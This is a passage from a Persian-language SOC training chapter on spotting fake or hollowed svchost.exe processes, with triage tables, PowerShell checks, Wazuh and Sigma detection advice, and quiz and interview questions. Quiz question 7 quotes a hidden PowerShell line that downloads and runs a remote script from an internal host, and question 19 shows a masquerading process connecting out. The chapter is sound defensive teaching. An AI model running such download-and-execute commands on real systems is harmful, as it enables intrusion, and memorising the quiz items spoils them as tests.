7480  7212  C:\Users\r.karimi\AppData\Local\Temp\upd.exe C:\Windows\System32\svchost.exe       CORP\r.karimi                 C:\Windows\System32\svchost.exe
8016  7952  C:\ProgramData\Intel\igfxsvc.exe             C:\Windows\svchost.exe                NT AUTHORITY\SYSTEM           C:\Windows\system32\svchost.exe -k netsvcs -p
```

### 4.2 خواسته‌ها

1. برای هر PID بگویید legitimate است یا مشکوک.
2. دلیل را فقط با چهار ویژگی بیان کنید: parent، path، user و command line.
3. برای هر مورد مشکوک بگویید با چه دستوری تأییدش می‌کنید.
4. مشخص کنید کدام مورد را باید فوراً escalate کرد و چرا.
5. ‏technique مربوط در ATT&CK v20.1 را بنویسید.

قبل از خواندن جواب، خودتان جدول را پر کنید.

### 4.3 راه‌حل

ترتیب بررسی که در این جدول استفاده شده:

```mermaid
flowchart TD
    A["svchost.exe process"] --> B{"Image = C:\Windows\System32\svchost.exe ?"}
    B -- "no" --> F1["Fake: masquerading T1036.005<br/>confirm: hash, OriginalFileName, 7045 / 4698"]
    B -- "yes" --> C{"Parent = C:\Windows\System32\services.exe ?"}
    C -- "no" --> F2["Real file, abnormal start<br/>suspect hollowing / injection T1055<br/>memory capture, escalate"]
    C -- "yes" --> D{"Command line has -k ?"}
    D -- "no" --> F2
    D -- "yes" --> E{"User = SYSTEM / LOCAL SERVICE / NETWORK SERVICE<br/>or per-user service?"}
    E -- "no" --> F3["Review: which service? tasklist /svc"]
    E -- "yes" --> OK["Legitimate"]
```


| PID | parent | path | user | command line | حکم |
|---|---|---|---|---|---|
| 996 | ‏services.exe درست | ‏System32 درست | ‏SYSTEM درست | ‏-k DcomLaunch -p درست | legitimate |
| 1304 | درست | درست | درست | ‏-s Schedule درست | legitimate |
| 2240 | درست | درست | ‏LOCAL SERVICE درست | ‏-s EventLog درست | legitimate |
| 5172 | درست | درست | ‏user عادی، ولی per-user service | ‏-k UnistackSvcGroup -s CDPUserSvc درست | legitimate |
| 6044 | ‏services.exe درست | ‏ProgramData غلط | ‏SYSTEM ظاهراً درست | ‏-k netsvcs ظاهراً درست | جعلی: یک service مخرب که binary آن svchost.exe نام گرفته |
| 7480 | یک exe در Temp غلط | ‏System32 درست | ‏user عادی بدون per-user service | بدون -k غلط | فایل واقعی ویندوز با رفتار غیرعادی: نشانهٔ احتمالی process hollowing |
| 8016 | یک exe در ProgramData غلط | ‏C:\Windows غلط | SYSTEM | ادعای System32 دارد ولی دروغ است | جعلی، و command line آن جعل شده |

توضیح هر مورد مشکوک:

**PID 6044** :
‏parent و user و command line همه درست به نظر می‌رسند.
فقط path غلط است.
این همان نسخه C شبیه‌سازی ماست: یک service که ImagePath آن به یک svchost.exe جعلی اشاره می‌کند (T1543.003 Windows Service و T1036.005 Match Legitimate Resource Name or Location).
تأیید:

```powershell
# WS02, elevated PowerShell
Get-CimInstance Win32_Service | Where-Object { $_.ProcessId -eq 6044 } | Select-Object Name, DisplayName, PathName, StartName, StartMode
Get-FileHash C:\ProgramData\Microsoft\svchost.exe, C:\Windows\System32\svchost.exe -Algorithm SHA256
(Get-Item C:\ProgramData\Microsoft\svchost.exe).VersionInfo | Select-Object OriginalFilename, FileDescription, CompanyName
Get-WinEvent -FilterHashtable @{ LogName='System'; Id=7045 } -MaxEvents 20 | Where-Object { $_.Message -match 'ProgramData\\Microsoft\\svchost\.exe' } | Format-List TimeCreated, Message
```

اگر hash با System32\svchost.exe یکی نیست و OriginalFilename چیزی غیر از svchost.exe است، true positive است.
‏event 7045 زمان نصب service و حساب اجرای آن را می‌دهد.
این شروع timeline شماست.

**PID 7480** :
‏path درست است، پس فایل احتمالاً خود svchost.exe ویندوز است.
ولی svchost واقعی هیچ‌وقت بدون -k و از یک exe در پوشهٔ Temp اجرا نمی‌شود.
این الگوی کلاسیک process hollowing است: بدافزار یک process سالم را suspended می‌سازد، کد خودش را جایگزین می‌کند و ادامه می‌دهد (T1055.012 Process Hollowing).
این مورد اولویت اول escalation است، چون کد مهاجم احتمالاً همین حالا داخل یک process با ظاهر سالم اجرا می‌شود و hash فایل روی دیسک هیچ چیزی را لو نمی‌دهد.
تأیید اولیه:

```powershell
# WS02, elevated PowerShell
Get-CimInstance Win32_Process -Filter 'ProcessId=7212' | Select-Object ProcessId, Name, ExecutablePath, CommandLine, CreationDate
Get-NetTCPConnection -OwningProcess 7480 -ErrorAction SilentlyContinue | Select-Object LocalAddress, LocalPort, RemoteAddress, RemotePort, State
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath '*[System[EventID=1] and EventData[Data[@Name="ProcessId"]="7480"]]' -MaxEvents 5 | Format-List TimeCreated, Message
```

اگر Sysmon config شما event 25 (ProcessTampering) را ثبت کند، آن را هم برای همین PID بگردید.
تأیید قطعی hollowing نیاز به memory analysis دارد که در فصل‌های DFIR انجام می‌دهیم.
تا آن موقع: process را kill نکنید، از حافظه capture بگیرید و ماشین را با هماهنگی client ایزوله کنید.

**PID 8016** :
‏path برابر C:\Windows\svchost.exe است، نه System32.
‏command line ادعا می‌کند `C:\Windows\system32\svchost.exe` است.
این تناقض یعنی سازنده (igfxsvc.exe) command line را عمداً جعل کرده.
‏command line رشته‌ای است که سازنده به CreateProcess می‌دهد، نه مسیر واقعی فایل.
برای همین همیشه Image (یا NewProcessName) را به command line ترجیح دهید.
‏parent هم خودش مشکوک است: igfxsvc.exe اسم شبیه درایور گرافیک Intel دارد ولی از ProgramData اجرا می‌شود.
تأیید:

```powershell
# WS02, elevated PowerShell
Get-AuthenticodeSignature C:\Windows\svchost.exe, C:\ProgramData\Intel\igfxsvc.exe | Format-Table Path, Status, @{n='Signer';e={$_.SignerCertificate.Subject}}
Get-CimInstance Win32_Process -Filter 'ProcessId=7952' | Select-Object ProcessId, ParentProcessId, ExecutablePath, CommandLine, CreationDate
```

### 4.4 Verification

برای اینکه مطمئن شوید روش شما در lab درست کار می‌کند:

1. شبیه‌سازی نسخه A، B و C از بخش 3.6 را روی WS01 دوباره اجرا کنید.
2. اسکریپت triage را اجرا کنید:

```powershell
# WS01, elevated PowerShell
.\BASE-01-Get-SvchostTriage.ps1 | Format-Table PID, PPID, ParentPath, Path, User, OriginalFilename, SignatureStatus, Verdict -AutoSize -Wrap
.\BASE-01-Get-SvchostTriage.ps1 -OutCsv C:\Temp\WS01-svchost-triage.csv
```

3. هر سه نسخه باید Verdict غیر از OK بگیرند و svchostهای سالم OK.
4. در Wazuh dashboard باید rule 100110 برای هر سه نسخه و rule 100120 برای نسخهٔ 4688 همان‌ها alert داده باشد.
5. اگر این تست را قبل از نصب ruleهای این فصل انجام دهید، rule پیش‌فرض 61618 باید برای نسخه A و B alert بدهد و برای نسخه C نه.
   بعد از نصب، همان eventها با rule 100110 alert می‌شوند.
   اگر نتیجهٔ شما فرق داشت، نسخهٔ Wazuh را بنویسید و فایل 0595-win-sysmon_rules.xml را روی manager نگاه کنید.

**داده حساس** : خروجی triage شامل نام کاربران و command lineهاست.
فایل CSV را فقط در پوشهٔ پرونده نگه دارید و بعد از بستن ticket طبق قرارداد client حذف کنید.

## 5. اشتباه‌های رایج و نکته‌های میدانی

- **اعتماد به command line** : command line را سازنده تعیین می‌کند.
  مسیر واقعی Image یا NewProcessName است.
- ‏**orphan یعنی مخرب؟ نه** : csrss.exe، wininit.exe، winlogon.exe و explorer.exe پدر زنده ندارند.
  این طبیعی است.
- ‏**PID reuse** : بعد از چند ساعت، PPID ممکن است به یک process بی‌ربط اشاره کند.
  در Sysmon به ParentProcessGuid تکیه کنید و در CIM زمان ساخت پدر و فرزند را مقایسه کنید.
- **خواندن اشتباه فیلد ProcessId در 4688** : در 4688، ProcessId یعنی PID سازنده.
  ‏PID جدید در NewProcessId است و هر دو hex هستند.
- ‏**Subject در 4688** : Subject حساب سازنده است.
  برای processی که services.exe می‌سازد، Subject همان WS01$ است، حتی اگر service با حساب دیگری اجرا شود.
  حساب واقعی service را از 7045 یا 4697 یا registry بخوانید.
- **فقط روشن کردن subcategory** : بدون policy مربوط به command line، 4688 فقط مسیر را دارد و برای investigation کافی نیست.
- ‏**auditpol محلی روی ماشین دامینی** : اگر GPO هم advanced audit policy دارد، تنظیم محلی شما در refresh بعدی پاک می‌شود.
  منبع حقیقت GPO است.
- **اندازهٔ Security log** : 20 MB پیش‌فرض روی یک سرور شلوغ ممکن است فقط چند ساعت را نگه دارد.
  قبل از investigation با `wevtutil gl Security` ببینید log تا کی عقب می‌رود.
- ‏**Sysmon بدون config** : Sysmon با config پیش‌فرض تقریباً فقط process create و چند event دیگر را ثبت می‌کند.
  ‏network و registry را ندارد.
- ‏**config دیده‌نشده** : community config را بدون خواندن exclusionها روی client نصب نکنید.
  یک exclusion بد یعنی نقطهٔ کور.
- **هم‌زمانی Sysmon داخلی و standalone** : روی Windows 11 و Server 2025 جدید، اگر feature داخلی را فعال کرده‌اید، standalone نصب نمی‌شود.
  اول ببینید کدام را دارید.
- ‏**case sensitivity در SIEM** : مسیرها در eventها گاهی System32 و گاهی system32 نوشته می‌شوند.
  ‏query دقیق در Wazuh (keyword) حساس به حروف است.
  در ruleهای Wazuh از pcre2 با `(?i)` استفاده کنید.
- ‏**signature معتبر یعنی svchost؟ نه** : PING.EXE کپی‌شده هم signature معتبر Microsoft دارد، چون فایل‌های سیستمی با catalog امضا شده‌اند و catalog بر اساس hash کار می‌کند.
  پس «Verified : Microsoft Windows» فقط می‌گوید فایل مال Microsoft است، نه اینکه svchost است.
  ‏OriginalFilename و hash را با نسخهٔ System32 مقایسه کنید.
  این رفتار را روی lab خودتان با Get-AuthenticodeSignature روی فایل کپی‌شده تأیید کنید.
- ‏**parent قابل جعل است** : مهاجم می‌تواند هنگام ساخت process یک parent دلخواه تعیین کند (T1134.004 Parent PID Spoofing).
  تا جایی که من می‌دانم، هم Sysmon و هم 4688 همان parent جعلی را نشان می‌دهند.
  پس parent به‌تنهایی حکم نمی‌دهد.
  ترکیب parent، path، user و command line حکم می‌دهد.

## 6. نکته‌های senior در برابر junior

### 6.1 «alert نیامد، پس تمیز است»

- **موقعیت** : یک service مخرب binary خودش را `C:\ProgramData\Microsoft\svchost.exe` نامیده و services.exe آن را اجرا می‌کند.
  ‏SIEM Wazuh با ruleset پیش‌فرض است.
- ‏**junior** : می‌بیند rule مربوط به «Suspicious Process - svchost.exe» (61618) وجود دارد و alertی نیامده.
  نتیجه می‌گیرد svchostها سالم‌اند.
- ‏**senior** : rule را می‌خواند.
  در Wazuh 4.14.11، rule 61618 هر svchost را level 12 می‌کند ولی rule فرزند 61619 اگر parentImage شامل `\services.exe` باشد level را صفر می‌کند.
  مسیر خود svchost چک نمی‌شود و حتی مسیر services.exe هم چک نمی‌شود.
  پس یک service مخرب هیچ alertی نمی‌سازد.
  ‏senior یک rule فرزند برای مسیر اضافه می‌کند (rule 100110 و 100112 در این فصل).
- **درس** : نبودن alert فقط به اندازهٔ منطق rule ارزش دارد.
  ‏rule را بخوانید.

### 6.2 command line دروغ می‌گوید

- **موقعیت** : یک process با command line `C:\Windows\system32\svchost.exe -k netsvcs -p` دیده می‌شود.
- ‏**junior** : command line را می‌خواند، مسیر System32 و -k را می‌بیند و آن را سالم اعلام می‌کند.
- ‏**senior** : به Image (Sysmon) یا NewProcessName (4688) نگاه می‌کند که از kernel می‌آید.
  ‏command line را سازنده می‌نویسد و می‌تواند هر چیزی باشد.
  ‏senior همچنین می‌داند که config معروف SwiftOnSecurity بعضی svchostها را با شرط `CommandLine is` exclude می‌کند.
  یعنی processی که command line دقیق یک svchost سالم را جعل کند، اصلاً event 1 نمی‌سازد.
  ‏senior exclusionها را روی ترکیب Image و ParentImage می‌گذارد، نه روی command line تنها.
- **درس** : Image را باور کنید، command line را verify کنید، و هیچ exclusionی را فقط روی فیلدی که مهاجم کنترل می‌کند نگذارید.

### 6.3 svchost با user عادی

- **موقعیت** : در triage یک svchost.exe با user CORP\r.karimi پیدا می‌شود.
- ‏**junior** : «svchost باید SYSTEM باشد» را حفظ کرده و ticket را به‌عنوان compromise escalate می‌کند.
  چند ساعت وقت تیم IR هدر می‌رود.
- ‏**senior** : -k و -s را نگاه می‌کند.
  ‏UnistackSvcGroup و serviceهایی مثل CDPUserSvc_xxxxx per-user service هستند و با token کاربر اجرا می‌شوند.
  ‏parent هم services.exe و مسیر System32 است.
  پس benign است.
- **درس** : baseline را با شرایط مرزی‌اش حفظ کنید، نه با یک جملهٔ کلی.

### 6.4 audit روشن است، ولی event به SIEM نمی‌رسد

- **موقعیت** : تیم برای یک hunt دربارهٔ token manipulation subcategory «Token Right Adjusted Events» را روشن می‌کند.
  ‏event 4703 در Event Viewer دیده می‌شود ولی در Wazuh نه.
- ‏**junior** : فکر می‌کند GPO اعمال نشده و ساعت‌ها روی auditpol و gpresult وقت می‌گذارد.
- ‏**senior** : می‌داند ossec.conf پیش‌فرض agent ویندوز Wazuh برای channel Security یک query دارد که 4703، 4663، 4656، 4658، 5156 و چند event دیگر را دور می‌ریزد.
  اول pipeline را از سر تا ته چک می‌کند: تولید event، جمع‌آوری agent، decoder، rule و index.
- **درس** : «event تولید می‌شود» با «event در SIEM هست» فرق دارد.
  هر لایه را جدا تست کنید.

### 6.5 Type 1 یعنی admin؟

- **موقعیت** : در 4688 مقدار TokenElevationType برابر %%1936 (TokenElevationTypeDefault یا Type 1) است.
- ‏**junior** : «Type 1 = full token» را می‌خواند و گزارش می‌دهد که user دسترسی admin داشته.
- ‏**senior** : می‌داند Type 1 یعنی token تقسیم نشده.
  ‏user عادی، serviceها، حساب Administrator داخلی و سیستمی با UAC خاموش همه Type 1 می‌گیرند.
  برای سطح دسترسی به MandatoryLabel (Medium یا High) و عضویت گروه نگاه می‌کند.
  ‏Type 2 (%%1937) یعنی برنامه واقعاً elevated شده.
- **درس** : هر فیلد را با معنی دقیقش بخوانید، نه با اسمش.

### 6.6 signature معتبر Microsoft

- **موقعیت** : Process Explorer برای یک svchost.exe در مسیر عجیب نوشته «(Verified) Microsoft Windows».
- ‏**junior** : signature معتبر را دلیل سلامت می‌گیرد و پرونده را می‌بندد.
- ‏**senior** : می‌داند فایل‌های سیستمی ویندوز با catalog امضا شده‌اند و یک کپی rename‌شده از هر binary ویندوز همچنان «Verified» است.
  مهاجم‌ها دقیقاً از همین برای living off the land استفاده می‌کنند.
  ‏senior hash و OriginalFilename را با نسخهٔ System32 مقایسه می‌کند.
- **درس** : signature می‌گوید چه کسی فایل را ساخته، نه اینکه فایل همان چیزی است که اسمش ادعا می‌کند.

### 6.7 command-line logging و داده‌های client

- **موقعیت** : بعد از روشن کردن command-line logging، اسکریپت‌های پشتیبان client با رمز عبور در آرگومان‌ها در SIEM دیده می‌شوند.
- ‏**junior** : متوجه نمی‌شود، یا یک نمونه از event را با رمز کامل در گزارش و چت تیم کپی می‌کند.
- ‏**senior** : قبل از روشن کردن logging به client می‌گوید که command line ممکن است secret داشته باشد.
  دسترسی به index را محدود می‌کند، در گزارش‌ها رمزها را mask می‌کند و به client توصیه می‌کند اسکریپت‌ها را اصلاح کند.
- **درس** : telemetry بهتر یعنی دادهٔ حساس‌تر.
  از روز اول برای آن برنامه داشته باشید.

## 7. خلاصهٔ دستورها و queryها

| دستور یا query | ابزار | کاربرد | مثال آماده |
|---|---|---|---|
| Get-CimInstance Win32_Process | ‏PowerShell روی WS01 | ‏PID، PPID، مسیر و command line | `Get-CimInstance Win32_Process -Filter "Name='svchost.exe'" -Property ProcessId,ParentProcessId,ExecutablePath,CommandLine` |
| Invoke-CimMethod GetOwner | ‏PowerShell روی WS01 | ‏user صاحب process | `Get-CimInstance Win32_Process -Filter 'ProcessId=1312' \| Invoke-CimMethod -MethodName GetOwner` |
| tasklist /svc | ‏cmd روی WS01 | ‏serviceهای داخل هر svchost | `tasklist /svc /fi "imagename eq svchost.exe"` |
| sc.exe qc | ‏cmd روی WS01 | ‏ImagePath، نوع start و حساب service | `sc.exe qc BASE01Svc` |
| Get-ItemProperty | ‏PowerShell روی WS01 | تعریف service در registry | `Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Services\BASE01Svc` |
| schtasks /query | ‏cmd روی WS01 | جزئیات task | `schtasks /query /tn "BASE01\FakeSvchost" /v /fo LIST` |
| whoami | ‏cmd روی WS01 | ‏privilegeها و گروه‌های token فعلی | ‏`whoami /priv` و `whoami /groups` |
| auditpol /get | ‏cmd elevated روی WS01 | وضعیت یک subcategory | `auditpol /get /subcategory:{0CCE922B-69AE-11D9-BED3-505054503030}` |
| auditpol /backup | ‏cmd elevated روی WS01 | ‏backup از audit policy | `auditpol /backup /file:C:\Windows\Temp\auditpol-before.csv` |
| gpresult | ‏cmd روی WS01 | ‏GPOهای اعمال‌شده | `gpresult /r /scope computer` |
| Set-GPRegistryValue | ‏PowerShell روی DC01 | تنظیم policy مبتنی بر registry در GPO | `Set-GPRegistryValue -Name 'BASE01-Audit-Baseline' -Key 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit' -ValueName ProcessCreationIncludeCmdLine_Enabled -Type DWord -Value 1` |
| wevtutil gl | ‏cmd روی WS01 | اندازه و وضعیت یک channel | `wevtutil gl Microsoft-Windows-TaskScheduler/Operational` |
| wevtutil sl | ‏cmd elevated روی WS01 | فعال کردن channel | `wevtutil sl Microsoft-Windows-TaskScheduler/Operational /e:true` |
| Sysmon64 -i | ‏PowerShell elevated روی WS01 | نصب Sysmon با config | `C:\Tools\Sysmon\Sysmon64.exe -accepteula -i C:\Tools\Sysmon\sysmonconfig.xml` |
| Sysmon64 -c | ‏PowerShell elevated روی WS01 | به‌روزرسانی یا نمایش config | `C:\Tools\Sysmon\Sysmon64.exe -c C:\Tools\Sysmon\sysmonconfig.xml` |
| fltmc filters | ‏cmd elevated روی WS01 | دیدن driver مربوط به Sysmon | ‏`fltmc filters` و دنبال SysmonDrv بگردید |
| Get-WinEvent -FilterHashtable | ‏PowerShell elevated روی WS01 | خواندن 4688 | `Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688;StartTime=(Get-Date).AddHours(-1)}` |
| Get-WinEvent -FilterXPath | ‏PowerShell elevated روی WS01 | ‏Sysmon event 1 با مقدار دقیق | `Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath "*[System[EventID=1] and EventData[Data[@Name='OriginalFileName']='svchost.exe']]" -MaxEvents 20` |
| Get-AuthenticodeSignature | ‏PowerShell روی WS01 | وضعیت signature | `Get-AuthenticodeSignature C:\ProgramData\Microsoft\svchost.exe` |
| Get-FileHash | ‏PowerShell روی WS01 | مقایسهٔ hash با نسخهٔ سالم | `Get-FileHash C:\ProgramData\Microsoft\svchost.exe, C:\Windows\System32\svchost.exe -Algorithm SHA256` |
| VersionInfo | ‏PowerShell روی WS01 | ‏OriginalFilename فایل روی دیسک | `(Get-Item C:\ProgramData\Microsoft\svchost.exe).VersionInfo.OriginalFilename` |
| Get-CimInstance __EventFilter | ‏PowerShell elevated روی WS01 | فهرست WMI event filterها | `Get-CimInstance -Namespace root\subscription -ClassName __EventFilter` |
| Get-CimInstance __FilterToConsumerBinding | ‏PowerShell elevated روی WS01 | فهرست bindingهای WMI | `Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding` |
| wazuh-analysisd -t | ‏bash روی Wazuh manager | تست ruleها قبل از restart | `/var/ossec/bin/wazuh-analysisd -t` |
| tail alerts.json | ‏bash روی Wazuh manager | دیدن alertهای زنده هنگام شبیه‌سازی | `tail -f /var/ossec/logs/alerts/alerts.json \| grep --line-buffered '"id":"100110"'` |
| verify-agent-conf | ‏bash روی Wazuh manager | تست agent.conf | `/var/ossec/bin/verify-agent-conf -f /var/ossec/etc/shared/default/agent.conf` |
| ‏DQL روی wazuh-alerts | Wazuh dashboard > Discover | پیدا کردن svchost جعلی | `rule.id:(100110 or 100112 or 100120)` |
| ‏DQL روی wazuh-alerts | Wazuh dashboard > Discover | ‏svchost خارج از System32 | `data.win.system.eventID:1 and data.win.eventdata.image:*svchost.exe and not data.win.eventdata.image:"C:\Windows\System32\svchost.exe"` |
| BASE-01-Get-SvchostTriage.ps1 | ‏PowerShell elevated روی WS01 | ‏triage زنده svchostها | `.\BASE-01-Get-SvchostTriage.ps1 -OutCsv C:\Temp\WS01-svchost-triage.csv` |
| BASE-01-Get-ProcessCreation.ps1 | ‏PowerShell elevated روی WS01 | 4688 و Sysmon 1 کنار هم | `.\BASE-01-Get-ProcessCreation.ps1 -ImageName svchost.exe -StartTime '2026-12-08 10:40' -EndTime '2026-12-08 11:05'` |

## 8. سؤال‌های آزمون

اول همه را حل کنید.
کلید جواب در انتهای فصل است.

**سؤال 1 (چندگزینه‌ای، آسان)** : parent طبیعی svchost.exe کدام است؟
الف) wininit.exe
ب) services.exe
ج) explorer.exe
د) smss.exe

**سؤال 2 (چندگزینه‌ای، آسان)** : کدام process همیشه PID برابر 4 دارد؟
الف) smss.exe
ب) System
ج) csrss.exe
د) lsass.exe

**سؤال 3 (جواب کوتاه)** : چرا winlogon.exe و explorer.exe در Process Explorer پدر زنده ندارند؟
آیا این مشکوک است؟

**سؤال 4 (چندگزینه‌ای)** : در event 4688، PID پروسس سازنده در کدام فیلد است؟
الف) NewProcessId
ب) ProcessId
ج) SubjectLogonId
د) TargetLogonId

**سؤال 5 (جواب کوتاه)** : برای اینکه 4688 همراه با command line ثبت شود، کدام تنظیمات لازم است؟
مسیر GPO هر کدام را بنویسید.

**سؤال 6 (چندگزینه‌ای)** : مقدار %%1938 در TokenElevationType یعنی:
الف) user عادی بدون split token
ب) برنامهٔ elevated
ج) عضو Administrators که برنامه را بدون elevation اجرا کرده
د) process سیستمی

**سؤال 7 (خواندن log)** : این Sysmon event 1 روی WS01 ثبت شده.
چه چیزی مشکوک است و کدام technique در ATT&CK را نشان می‌دهد؟

```text
UtcTime: 2026-12-08 09:14:52.006
ProcessId: 9320
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine: powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://10.10.99.5/a.ps1')"
User: CORP\it.admin
IntegrityLevel: High
ParentProcessId: 3384
ParentImage: C:\Windows\System32\wbem\WmiPrvSE.exe
ParentCommandLine: C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding
```

**سؤال 8 (نوشتن query)** : یک دستور PowerShell بنویسید که همهٔ eventهای 7045 در 24 ساعت گذشته روی WS01 را برگرداند که ImagePath آن‌ها شامل `\System32\` یا `\SysWOW64\` نیست.

**سؤال 9 (نوشتن rule)** : بخش detection یک rule در Sigma بنویسید که svchost.exe واقعی (مسیر System32) را وقتی parent آن services.exe نیست پیدا کند.

**سؤال 10 (جواب کوتاه)** : فایل XML یک scheduled task و اطلاعات registry آن کجا ذخیره می‌شوند؟
‏«hidden task» چطور ساخته می‌شود و با کدام Sysmon event دیده می‌شود؟

**سؤال 11 (چندگزینه‌ای)** : کدام Sysmon event اتصال filter به consumer در WMI را ثبت می‌کند؟
الف) 19
ب) 20
ج) 21
د) 22

**سؤال 12 (جواب کوتاه)** : تفاوت System 7045 و Security 4697 چیست؟
کدام بدون تنظیم audit policy ثبت می‌شود؟

**سؤال 13 (خواندن log)** : در یک 4688، Creator Subject برابر `CORP\WS01$` با Logon ID برابر 0x3E7 است و Creator Process Name برابر `C:\Windows\System32\services.exe`.
آیا از همین event می‌توانید بگویید process جدید با چه حسابی اجرا شده؟
اگر نه، کجا را نگاه می‌کنید؟

**سؤال 14 (چندگزینه‌ای)** : در Sysmon event 10 با TargetImage برابر lsass.exe، مقدار GrantedAccess برابر 0x1010 یعنی:
الف) terminate
ب) PROCESS_QUERY_LIMITED_INFORMATION و PROCESS_VM_READ
ج) PROCESS_ALL_ACCESS
د) CreateRemoteThread

**سؤال 15 (سبک مصاحبه، از نکته‌های senior)** : SIEM شما Wazuh با ruleset پیش‌فرض است.
یک service مخرب binary خود را `C:\ProgramData\Microsoft\svchost.exe` نامیده.
مدیر SOC می‌پرسد: «ما rule مخصوص svchost داریم و alertی نیامده، پس مشکلی نیست؟» چه جوابی می‌دهید؟

**سؤال 16 (سبک مصاحبه، از نکته‌های senior)** : همکار شما یک exclusion در Sysmon config نوشته: `<CommandLine condition="is">C:\Windows\system32\svchost.exe -k netsvcs -p</CommandLine>`.
چرا این exclusion خطرناک است و چطور اصلاحش می‌کنید؟

**سؤال 17 (سبک مصاحبه، از نکته‌های senior)** : subcategory «Token Right Adjusted Events» را روشن کرده‌اید و 4703 در Event Viewer دیده می‌شود، ولی در Wazuh نه.
اولین جایی که چک می‌کنید کجاست و چرا؟

**سؤال 18 (نوشتن rule)** : یک rule در Wazuh بنویسید که svchost.exe با مسیر درست ولی بدون آرگومان -k را با level 10 alert کند.
مشخص کنید rule شما فرزند کدام rule پیش‌فرض است و چرا.

**سؤال 19 (سناریو)** : ساعت 13:44:10 به وقت تهران (10:14:10 UTC) روز 2026-12-09 این دو event از WS01 می‌رسد:

```text
Sysmon 1   UtcTime: 2026-12-09 10:14:10.552  ProcessId: 4412  Image: C:\Windows\System32\svchost.exe
           CommandLine: C:\Windows\System32\svchost.exe  User: CORP\m.ahmadi  IntegrityLevel: Medium
           ParentProcessId: 2980  ParentImage: C:\Users\m.ahmadi\Downloads\Invoice_2026_12.exe
Sysmon 3   UtcTime: 2026-12-09 10:14:13.071  ProcessId: 4412  Image: C:\Windows\System32\svchost.exe
           User: CORP\m.ahmadi  Protocol: tcp  DestinationIp: 10.10.99.5  DestinationPort: 443
```

حکم شما چیست؟
پنج قدم بعدی را به ترتیب بنویسید.
کدام techniqueها در ATT&CK درگیرند؟

**سؤال 20 (سناریو)** : GPO با نام BASE01-Audit-Baseline را ساخته‌اید.
روی WS01 همه چیز درست است.
روی WS02 event 4688 ثبت می‌شود ولی خط Process Command Line خالی است، و در Wazuh هیچ Sysmon eventی از WS02 نمی‌رسد.
دو مشکل جدا را چطور عیب‌یابی می‌کنید؟
برای هر کدام دستورها را بنویسید.

## 9. سؤال‌های مصاحبه

جواب‌ها در «کلید جواب مصاحبه» در انتهای فصل هستند.

1. ‏**[L1]** قدم‌به‌قدم توضیح دهید چطور تشخیص می‌دهید یک svchost.exe سالم است یا نه.
2. ‏**[L1]** تفاوت Security 4688 و Sysmon event 1 چیست؟
   اگر فقط یکی را بتوانید داشته باشید، کدام را انتخاب می‌کنید؟
3. ‏**[L1]** access token چیست و SeDebugPrivilege چه اجازه‌ای می‌دهد؟
4. ‏**[L1]** parent طبیعی lsass.exe چیست و چرا child process یا handle به lsass.exe برای ما مهم است؟
5. ‏**[L2]** یک alert می‌گوید «svchost.exe با user غیر SYSTEM اجرا شده».
   اول چه چیزی را چک می‌کنید؟
6. ‏**[L2]** چرا PID برای ساختن process tree در یک investigation کافی نیست؟
7. ‏**[L2]** چطور یک scheduled task مخرب را تشخیص می‌دهید؟
   از کدام eventها استفاده می‌کنید؟
   اگر task مخفی شده باشد چه؟
8. ‏**[L2]** همکاری می‌گوید: «signature این فایل Microsoft است، پس سالم است.» چه جوابی می‌دهید؟
9. ‏**[L2]** برای 500 workstation process creation auditing را چطور rollout می‌کنید و دربارهٔ چه ریسکی به client هشدار می‌دهید؟
10. ‏**[L3]** برای client با 2000 endpoint و SIEM که بر اساس حجم لایسنس می‌شود، چطور Sysmon config انتخاب و tune می‌کنید؟
11. ‏**[L3]** مهاجم Sysmon را روی یک host از کار انداخته.
    چطور متوجه می‌شوید؟
12. ‏**[L3]** persistence با WMI را کجا جست‌وجو می‌کنید و چطور بدون از بین بردن evidence پاکش می‌کنید؟
13. ‏**[L2، تجربه]** از lab خودتان یک مورد بگویید که در آن یک detection کار نکرد و چطور درستش کردید.

## 10. افزوده‌ها

این بخش ایده‌هایی است که هنگام نوشتن فصل به ذهن رسید و همه پیاده شده‌اند.

- **افزوده 1، اسکریپت triage زنده** : `scripts/BASE-01-Get-SvchostTriage.ps1` برای هر svchost مسیر، parent (با چک PID reuse)، user، command line، signature، OriginalFilename و hash را جمع می‌کند و یک Verdict ساده می‌دهد.
  خروجی CSV برای پیوست ticket دارد.
- **افزوده 2، خواندن هم‌زمان 4688 و Sysmon 1** : `scripts/BASE-01-Get-ProcessCreation.ps1` هر دو منبع را به یک شکل درمی‌آورد و PIDهای hex را تبدیل می‌کند.
  اگر یکی از منابع event نداشته باشد، شکاف telemetry فوراً دیده می‌شود.
- **افزوده 3، تست مثبت و منفی ruleها** : در بخش 3.5 یک روش تست با alerts.json و یک تست منفی با restart کردن W32Time اضافه شد.
  هر rule باید هم روی شبیه‌سازی alert بدهد و هم روی svchost سالم ساکت بماند.
- **افزوده 4، detection روی 7045 و 4698** : در `rules/sigma/BASE-01-sigma-rules.yml` دو rule اضافه شد که svchost جعلی را در لحظهٔ نصب service و ساخت task می‌گیرند، نه فقط در لحظهٔ اجرا.
- **افزوده 5، تغییر tacticها در ATT&CK v19** : در بخش 2.11 توضیح داده شد که Defense Evasion به Stealth و Defense Impairment تقسیم شده و IDهای قدیمی مثل T1562.002 و T1070.001 در منابع قدیمی دیده می‌شوند.
  در همهٔ فصل‌ها از v20.1 استفاده می‌کنیم.
- **افزوده 6، Sysmon داخلی ویندوز** : در بخش 2.13 و 3.4 گفته شد که Windows 11 و Server 2025 یک Sysmon داخلی دارند که با standalone هم‌زمان کار نمی‌کند، و اسکریپت نصب آن را چک می‌کند.
- **افزوده 7، ساختار repo** : چون repo خالی بود، `README.md` با ساختار پوشه‌ها و جدول نام‌ها و IPهای lab اضافه شد.
  فایل‌های فصل‌های بعد همین الگو را دنبال می‌کنند.
- **افزوده 8، برای فردا بخوانید** : این منابع انگلیسی را بخوانید تا با متن مرجع راحت شوید:
  - ‏Microsoft Learn : صفحهٔ «4688(S): A new process has been created».
